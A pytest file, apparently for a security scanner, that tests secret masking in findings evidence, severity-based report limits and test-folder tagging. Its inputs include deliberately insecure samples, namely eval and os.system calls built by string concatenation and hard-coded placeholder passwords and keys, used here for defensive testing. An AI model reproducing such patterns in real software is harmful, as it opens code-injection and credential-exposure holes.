def test_a_known_secret_is_hidden_in_other_findings(scan):
    findings, _ = scan({"a.js": 'const password = "plainword";\neval("plainword" + x);\n'})
    assert [f.evidence for f in findings if f.category == "execution"] == ['eval("[masked, 9 characters]" + x);']


@pytest.mark.parametrize("name, line, other", [
    ("a.py", 'password: str = "plainword"', 'eval("plainword" + x)'),
    ("a.py", 'db = "mysql://root:plainword@db/app"', 'os.system("x plainword " + db)'),
    ("a.properties", "spring:datasource:password=plainword1", 'eval("plainword1" + x)'),
])
def test_only_the_value_of_a_secret_is_hidden_in_other_findings(scan, name, line, other):
    findings, _ = scan({name: line + "\n", "b.py": other + '\nhost: str = eval(y)\n'})
    evidence = " ".join(f.evidence for f in findings)
    assert len(findings) >= 2 and "plainword" not in evidence
    assert "host: str = eval(y)" in evidence   # the type was once taken for the secret


def test_secret_evidence_never_has_the_value():
    for text, secret in ((f'db["password"]="{SECRET}"', SECRET), (f"redis://:{SECRET}@", SECRET),
                         (FAKE["AWS_KEY"], FAKE["AWS_KEY"]), (f"  api_key: {SECRET}", SECRET)):
        assert secret not in secret_evidence(text)


def make(rule, number, severity="High", file="a.js", category="html"):
    return Finding(rule, "n", category, severity, "High", file, number, "e", "i", "f")


def test_limits_are_reported_and_keep_the_most_severe():
    report = finish([make("low", n, "Low") for n in range(1, 61)] + [make("top", 999, "Critical")])
    assert report["findings"][0]["rule_id"] == "top"
    assert len(report["findings"]) == 51
    assert report["findings_total"] == 61
    assert report["severity_counts"] == {"Critical": 1, "High": 0, "Medium": 0, "Low": 60}
    assert report["not_shown"] == {"total": 10, "by_rule": {"low": 10}, "message": "10 more not shown"}

    report = finish([make(f"r{rule}", n, file=f"{rule}.js") for rule in range(12) for n in range(50)])
    assert (len(report["findings"]), report["not_shown"]["total"]) == (500, 100)


def test_test_folders_are_tagged_and_double_hits_joined():
    report = finish([make("a", 1, file="src/tests/x.js"), make("a", 1, file="contest/x.js"), make("a", 1, file="test"),
                     make("b", 1, "Low", file="contest/x.js")])
    assert {f["file"]: f["notes"] for f in report["findings"]} == {
        "src/tests/x.js": ["in a test folder, may be a sample value"], "contest/x.js": [], "test": []}
